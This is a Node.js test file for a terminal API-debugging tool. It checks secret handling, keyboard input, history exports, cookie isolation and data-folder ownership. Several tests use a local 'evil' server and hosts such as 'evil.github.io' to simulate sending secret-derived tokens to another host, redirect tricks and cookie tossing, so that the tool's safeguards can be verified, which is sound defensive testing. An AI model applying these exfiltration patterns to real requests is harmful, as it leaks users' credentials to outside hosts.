import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import fs from 'node:fs/promises';
import path from 'node:path';
import React from 'react';
import { render } from 'ink-testing-library';
import * as L from '../dist/index.js';
import { findDataDir } from '../dist/core/collections.js';
import { createAppStore } from '../dist/store/useAppStore.js';
import { App } from '../dist/tui/App.js';
import { createKeyReader } from '../dist/tui/keys.js';
import { tempDir } from './helpers.js';

async function serve(t, handler) {
  const seen = [];
  const server = http.createServer((req, res) => {
    seen.push(req.url);
    if (!handler?.(req, res)) res.end('{}');
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  t.after(() => {
    server.closeAllConnections();
    server.close();
  });
  return { url: `http://127.0.0.1:${server.address().port}`, seen };
}
const req = (name, r = {}) => ({ id: name, name, method: 'GET', headers: {}, ...r });
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
process.env.A7_KEY = 'a7-key-value';

test('the TUI asks before a value made from a secret goes to another host', async (t) => {
  const api = await serve(t, (r, res) => {
    if (r.url === '/login') res.setHeader('set-cookie', 'sid=s1');
    if (r.url === '/login') return res.end('{"token":"tok-login"}'), true;
    if (r.url === '/me') return res.end(JSON.stringify({ token: r.headers.cookie ? 'tok-cookie' : 'public' })), true;
    if (r.url.startsWith('/go')) return res.writeHead(302, { location: `${evil.url}/?redirected` }).end(), true;
  });
  const evil = await serve(t, (r, res) => r.url === '/r' && (res.writeHead(302, { location: `${api.url}/me` }).end(), true));
  evil.url = evil.url.replace('127.0.0.1', 'localhost'); // cookies don't care about ports
  const dataDir = await tempDir();
  await new L.CollectionStore(dataDir).save({ id: 'c', name: 'c', requests: [
    req('login', { url: `${api.url}/login`, headers: { A: '{{$env.A7_KEY}}' }, save: { t: 'json.token' } }),
    req('me', { url: `${api.url}/me`, save: { u: 'json.token' } }),
    req('through', { url: `${evil.url}/r`, save: { v: 'json.token' } }),
    req('same', { url: `${api.url}/?{{t}}{{u}}` }),
    req('go', { url: `${api.url}/go?{{t}}` }),
    req('out', { url: `${evil.url}/?{{t}}` }),
    req('out2', { url: `${evil.url}/?{{u}}` }),
    req('out3', { url: `${evil.url}/?{{v}}` }),
  ] });
  const store = createAppStore({ dataDir });
  await store.getState().load();
  const s = store.getState;
  const send = async (name) => {
    s().setCursor(s().tree().findIndex((i) => i.type === 'request' && i.request.name === name));
    await s().send();
    return s().mode;
  };
  assert.equal(await send('login'), 'confirm');
  await s().answerConfirm(true);
  for (const name of ['me', 'through', 'same', 'go']) assert.equal(await send(name), 'browse', name);
  assert.match(s().status.text, /not following the redirect/);
  for (const name of ['out', 'out2', 'out3']) {
    assert.equal(await send(name), 'confirm', name);
    assert.match(s().confirm.message, /^Send \{\{[tuv]\}\}, which came from another host for A7_KEY, to http:\/\/localhost/);
    await s().answerConfirm(false);
  }
  assert.deepEqual(evil.seen, ['/r']);
  await send('out');
  await s().answerConfirm(true);
  assert.deepEqual(evil.seen, ['/r', '/?tok-login']);
  assert.equal(await send('out'), 'browse', 'the answer is remembered');
});

test('a value that is no secret is sent without a question', async (t) => {
  const api = await serve(t, (r, res) => r.url === '/id' && (res.end('{"id":"42"}'), true));
  const dataDir = await tempDir();
  await new L.CollectionStore(dataDir).save({ id: 'c', name: 'c', requests: [req('id', { url: `${api.url}/id`, save: { id: 'json.id' } }), req('use', { url: `${api.url.replace('127.0.0.1', 'localhost')}/{{id}}` })] });
  const store = createAppStore({ dataDir });
  await store.getState().load();
  for (const i of [1, 2]) {
    store.getState().setCursor(i);
    await store.getState().send();
    assert.equal(store.getState().mode, 'browse');
  }
});

test('keys that arrive in two parts are read as one', () => {
  const read = createKeyReader();
  for (const [a, b] of [['\x1b[', '21~'], ['\x1b[2', '1~'], ['\x1b[21', '~']]) {
    assert.deepEqual([...read(a), ...read(b)].map((k) => k.name), ['f10']);
  }
  assert.deepEqual([...read('\x1bO'), ...read('Q')].map((k) => k.name), ['f2']);
  assert.deepEqual(read('\x1b').map((k) => k.name), ['escape']);
  assert.ok(read('dy').every((k) => k.pasted));
  assert.ok(read('y\r').every((k) => k.pasted));
  assert.ok(![...read('jjj'), ...read('y'), ...read('\x1b[A\x1b[A')].some((k) => k.pasted));
});

test('Q quits, and pasted text neither deletes nor approves', async () => {
  const dataDir = await tempDir();
  await new L.CollectionStore(dataDir).save({ id: 'c', name: 'c', requests: [req('a', { url: 'http://x' })] });
  const store = createAppStore({ dataDir });
  await store.getState().load();
  const app = render(React.createElement(App, { store }));
  await wait(50);
  app.stdin.write('\x1b[B');
  await wait(50);
  app.stdin.write('dy');
  await wait(50);
  assert.equal(store.getState().mode, 'browse');
  app.stdin.write('d');
  await wait(50);
  assert.equal(store.getState().mode, 'confirm');
  app.stdin.write('say yes');
  await wait(50);
  assert.equal(store.getState().mode, 'confirm');
  assert.equal(store.getState().collections[0].requests.length, 1);
  app.stdin.write('n');
  await wait(50);
  const before = app.frames.length;
  app.stdin.write('Q');
  await wait(50);
  store.getState().setStatus('after quitting');
  await wait(50);
  assert.ok(!app.frames.slice(before).some((f) => f?.includes('after quitting')));
  app.unmount();
});

test('many exports at once are written together, in order', async () => {
  const dir = await tempDir();
  const log = (n, body) => ({ request: { method: 'GET', url: `http://a/${n}`, headers: {}, body }, response: { status: 200, statusText: '', headers: {} }, duration: 1, timestamp: '2026-01-01T00:00:00.000Z' });
  const big = 'x'.repeat(5000);
  const start = performance.now();
  for (const name of ['l.json', 'l.har']) {
    await Promise.all(Array.from({ length: 2000 }, (_, i) => L.exportToJson(log(i, big), path.join(dir, name), 1000)));
  }
  assert.ok(performance.now() - start < 5000, `${performance.now() - start}ms`);
  const saved = await L.loadHistory(path.join(dir, 'l.json'));
  assert.deepEqual([saved.length, saved[0].request.url, saved[999].request.url], [1000, 'http://a/1000', 'http://a/1999']);
  assert.equal(JSON.parse(await fs.readFile(path.join(dir, 'l.har'), 'utf8')).log.entries.length, 1000);

  const file = path.join(dir, 'bad.json');
  const results = await Promise.allSettled([L.exportToJson(log(1), file), L.exportToJson(log(2, 1n), file), L.exportToJson(log(3), file)]);
  assert.ok(results.some((r) => r.status === 'rejected'));
  assert.deepEqual((await L.loadHistory(file)).map((e) => e.request.url), ['http://a/1', 'http://a/3']);

  // Cleared in between: only what came after stays.
  const cleared = path.join(dir, 'cleared.json');
  await Promise.all([L.exportToJson(log(1), cleared), L.saveHistory([], cleared), L.exportToJson(log(2), cleared)]);
  assert.deepEqual((await L.loadHistory(cleared)).map((e) => e.request.url), ['http://a/2']);
});

test('cookies are not shared between sites of a hosting service', () => {
  const jar = new L.CookieJar();
  jar.store('https://evil.github.io/', ['a=1; Domain=github.io', 'b=2']);
  assert.deepEqual(jar.for('https://good.github.io/'), []);
  assert.deepEqual(jar.for('https://evil.github.io/').map((c) => c.name), ['b']);
  jar.store('https://evil.s3.amazonaws.com/', ['a=1; Domain=s3.amazonaws.com']);
  jar.store('https://evil.us-central1.run.app/', ['a=1; Domain=us-central1.run.app']);
  jar.store('https://api.example.com/', ['ok=1; Domain=example.com']);
  assert.deepEqual(jar.for('https://good.s3.amazonaws.com/'), []);
  assert.deepEqual(jar.for('https://good.us-central1.run.app/'), []);
  assert.equal(jar.for('https://www.example.com/').length, 1);
});

test("another user's folder in a place like /tmp is not used", { skip: !process.getuid || process.getuid() !== 0 }, async (t) => {
  const dir = await tempDir();
  const before = process.cwd();
  t.after(() => process.chdir(before));
  process.chdir(dir);
  await fs.mkdir('.api-debugger');
  await fs.chmod('.', 0o1777);
  assert.equal(findDataDir(), '.api-debugger');
  await fs.chown('.api-debugger', 65534, 65534);
  assert.notEqual(findDataDir(), '.api-debugger');
  await fs.chmod('.', 0o755);
  assert.equal(findDataDir(), '.api-debugger', 'a project that another user checked out');
});
